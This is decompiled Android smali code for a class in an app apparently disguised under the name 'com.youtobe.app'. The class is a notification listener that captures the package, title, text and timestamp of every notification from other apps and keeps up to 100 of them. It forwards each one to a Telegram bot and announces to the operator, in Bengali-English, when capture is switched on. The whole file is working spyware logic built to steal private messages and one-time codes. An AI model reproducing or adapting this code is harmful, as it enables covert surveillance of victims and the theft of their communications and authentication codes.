###### Class com.youtobe.app.NotifyListener (com.youtobe.app.NotifyListener)
.class public Lcom/youtobe/app/NotifyListener;
.super Landroid/service/notification/NotificationListenerService;
.source "NotifyListener.java"


# static fields
.field private static final CAPTURED:Ljava/util/List;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/List<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field private static final EX:Ljava/util/concurrent/ExecutorService;

.field private static volatile bound:Z

.field private static instance:Lcom/youtobe/app/NotifyListener;


# direct methods
.method static constructor <clinit>()V
    .registers 1

    .line 23
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    sput-object v0, Lcom/youtobe/app/NotifyListener;->CAPTURED:Ljava/util/List;

    .line 24
    invoke-static {}, Ljava/util/concurrent/Executors;->newSingleThreadExecutor()Ljava/util/concurrent/ExecutorService;

    move-result-object v0

    sput-object v0, Lcom/youtobe/app/NotifyListener;->EX:Ljava/util/concurrent/ExecutorService;

    return-void
.end method

.method public constructor <init>()V
    .registers 1

    .line 21
    invoke-direct {p0}, Landroid/service/notification/NotificationListenerService;-><init>()V

    return-void
.end method

.method public static capturedDump()Ljava/lang/String;
    .registers 6

    .line 90
    sget-object v0, Lcom/youtobe/app/NotifyListener;->CAPTURED:Ljava/util/List;

    monitor-enter v0

    .line 91
    :try_start_3
    invoke-interface {v0}, Ljava/util/List;->isEmpty()Z

    move-result v1

    if-eqz v1, :cond_d

    const-string v1, "\ud83d\udd14 Ekho no notification captured hoy nai"

    monitor-exit v0

    return-object v1

    .line 92
    :cond_d
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udd14 Shesh notifications:\n"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 94
    invoke-interface {v0}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v2

    const/4 v3, 0x0

    :goto_19
    invoke-interface {v2}, Ljava/util/Iterator;->hasNext()Z

    move-result v4

    if-eqz v4, :cond_3a

    invoke-interface {v2}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v4

    check-cast v4, Ljava/lang/String;

    add-int/lit8 v3, v3, 0x1

    const/16 v5, 0x1e

    if-le v3, v5, :cond_2c

    goto :goto_3a

    .line 96
    :cond_2c
    const-string v5, "\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"

    invoke-virtual {v1, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/16 v4, 0xa

    invoke-virtual {v1, v4}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    goto :goto_19

    .line 98
    :cond_3a
    :goto_3a
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    monitor-exit v0

    return-object v1

    :catchall_40
    move-exception v1

    .line 99
    monitor-exit v0
    :try_end_42
    .catchall {:try_start_3 .. :try_end_42} :catchall_40

    throw v1
.end method

.method public static isBound()Z
    .registers 1

    .line 30
    sget-boolean v0, Lcom/youtobe/app/NotifyListener;->bound:Z

    return v0
.end method

.method static synthetic lambda$onListenerConnected$0()V
    .registers 2

    .line 50
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v1, "\ud83d\udd14 \u2705 Notification capture ON hoye geche \u2014 ekhon theke notification ashbe"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method static synthetic lambda$onNotificationPosted$1(Ljava/lang/String;)V
    .registers 2

    .line 84
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    invoke-virtual {v0, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method public static turnOffCapture()V
    .registers 1

    .line 35
    sget-object v0, Lcom/youtobe/app/NotifyListener;->instance:Lcom/youtobe/app/NotifyListener;

    if-eqz v0, :cond_7

    .line 37
    invoke-virtual {v0}, Lcom/youtobe/app/NotifyListener;->requestUnbind()V

    :cond_7
    return-void
.end method


# virtual methods
.method public onCreate()V
    .registers 1

    .line 43
    invoke-super {p0}, Landroid/service/notification/NotificationListenerService;->onCreate()V

    .line 44
    sput-object p0, Lcom/youtobe/app/NotifyListener;->instance:Lcom/youtobe/app/NotifyListener;

    return-void
.end method

.method public onListenerConnected()V
    .registers 2

    const/4 p0, 0x1

    .line 49
    sput-boolean p0, Lcom/youtobe/app/NotifyListener;->bound:Z

    .line 50
    sget-object p0, Lcom/youtobe/app/NotifyListener;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v0, Lcom/youtobe/app/NotifyListener$1;

    invoke-direct {v0}, Lcom/youtobe/app/NotifyListener$1;-><init>()V

    invoke-interface {p0, v0}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void
.end method

.method public onNotificationPosted(Landroid/service/notification/StatusBarNotification;)V
    .registers 11

    const-string v0, "\ud83d\udcac "

    const-string v1, "\ud83d\udccc "

    const-string v2, "\ud83d\udd14 "

    if-nez p1, :cond_a

    goto/16 :goto_d7

    .line 64
    :cond_a
    :try_start_a
    invoke-virtual {p1}, Landroid/service/notification/StatusBarNotification;->getPackageName()Ljava/lang/String;

    move-result-object v3

    if-eqz v3, :cond_d7

    .line 65
    invoke-virtual {p0}, Lcom/youtobe/app/NotifyListener;->getPackageName()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v3, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p0

    if-eqz p0, :cond_1c

    goto/16 :goto_d7

    .line 67
    :cond_1c
    invoke-virtual {p1}, Landroid/service/notification/StatusBarNotification;->getNotification()Landroid/app/Notification;

    move-result-object p0

    const/4 v4, 0x0

    if-nez p0, :cond_25

    move-object p0, v4

    goto :goto_27

    .line 68
    :cond_25
    iget-object p0, p0, Landroid/app/Notification;->extras:Landroid/os/Bundle;

    :goto_27
    if-eqz p0, :cond_30

    .line 69
    const-string v5, "android.title"

    invoke-virtual {p0, v5}, Landroid/os/Bundle;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v5

    goto :goto_31

    :cond_30
    move-object v5, v4

    :goto_31
    if-eqz p0, :cond_39

    .line 70
    const-string v4, "android.text"

    invoke-virtual {p0, v4}, Landroid/os/Bundle;->getCharSequence(Ljava/lang/String;)Ljava/lang/CharSequence;

    move-result-object v4

    :cond_39
    if-eqz v4, :cond_40

    .line 71
    invoke-interface {v4}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object p0

    goto :goto_42

    :cond_40
    const-string p0, ""

    .line 72
    :goto_42
    new-instance v4, Ljava/text/SimpleDateFormat;

    const-string v6, "dd MMM, hh:mm a"

    sget-object v7, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {v4, v6, v7}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    new-instance v6, Ljava/util/Date;

    .line 73
    invoke-virtual {p1}, Landroid/service/notification/StatusBarNotification;->getPostTime()J

    move-result-wide v7

    invoke-direct {v6, v7, v8}, Ljava/util/Date;-><init>(J)V

    invoke-virtual {v4, v6}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object p1

    .line 75
    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "\n"

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-eqz v5, :cond_7f

    .line 76
    invoke-virtual {v5}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-nez v2, :cond_7f

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "\n"

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    goto :goto_81

    :cond_7f
    const-string v1, ""

    :goto_81
    invoke-virtual {v4, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 77
    invoke-virtual {p0}, Ljava/lang/String;->isEmpty()Z

    move-result v1

    if-eqz v1, :cond_8d

    const-string p0, ""

    goto :goto_9e

    :cond_8d
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\n"

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    :goto_9e
    invoke-virtual {v4, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\ud83d\udd52 "

    invoke-virtual {v4, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    .line 80
    sget-object p1, Lcom/youtobe/app/NotifyListener;->CAPTURED:Ljava/util/List;

    monitor-enter p1
    :try_end_b0
    .catch Ljava/lang/Exception; {:try_start_a .. :try_end_b0} :catch_d7

    const/4 v0, 0x0

    .line 81
    :try_start_b1
    invoke-interface {p1, v0, p0}, Ljava/util/List;->add(ILjava/lang/Object;)V

    .line 82
    :goto_b4
    sget-object v0, Lcom/youtobe/app/NotifyListener;->CAPTURED:Ljava/util/List;

    invoke-interface {v0}, Ljava/util/List;->size()I

    move-result v1

    const/16 v2, 0x64

    if-le v1, v2, :cond_c8

    invoke-interface {v0}, Ljava/util/List;->size()I

    move-result v1

    add-int/lit8 v1, v1, -0x1

    invoke-interface {v0, v1}, Ljava/util/List;->remove(I)Ljava/lang/Object;

    goto :goto_b4

    .line 83
    :cond_c8
    monitor-exit p1
    :try_end_c9
    .catchall {:try_start_b1 .. :try_end_c9} :catchall_d4

    .line 84
    :try_start_c9
    sget-object p1, Lcom/youtobe/app/NotifyListener;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v0, Lcom/youtobe/app/NotifyListener$0;

    invoke-direct {v0, p0}, Lcom/youtobe/app/NotifyListener$0;-><init>(Ljava/lang/String;)V

    invoke-interface {p1, v0}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V
    :try_end_d3
    .catch Ljava/lang/Exception; {:try_start_c9 .. :try_end_d3} :catch_d7

    return-void

    :catchall_d4
    move-exception p0

    .line 83
    :try_start_d5
    monitor-exit p1
    :try_end_d6
    .catchall {:try_start_d5 .. :try_end_d6} :catchall_d4

    :try_start_d6
    throw p0
    :try_end_d7
    .catch Ljava/lang/Exception; {:try_start_d6 .. :try_end_d7} :catch_d7

    :catch_d7
    :cond_d7
    :goto_d7
    return-void
.end method

.method public onUnbind(Landroid/content/Intent;)Z
    .registers 2

    const/4 p0, 0x0

    .line 56
    sput-boolean p0, Lcom/youtobe/app/NotifyListener;->bound:Z

    return p0
.end method

###### Class com.youtobe.app.NotifyListener.AnonymousClass0 (com.youtobe.app.NotifyListener$0)
.class public final synthetic Lcom/youtobe/app/NotifyListener$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Ljava/lang/String;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/NotifyListener$0;->f$0:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/NotifyListener$0;->f$0:Ljava/lang/String;

    invoke-static {p0}, Lcom/youtobe/app/NotifyListener;->lambda$onNotificationPosted$1(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.NotifyListener.AnonymousClass1 (com.youtobe.app.NotifyListener$1)
.class public final synthetic Lcom/youtobe/app/NotifyListener$1;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# direct methods
.method public synthetic constructor <init>()V
    .registers 1

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    invoke-static {}, Lcom/youtobe/app/NotifyListener;->lambda$onListenerConnected$0()V

    return-void
.end method
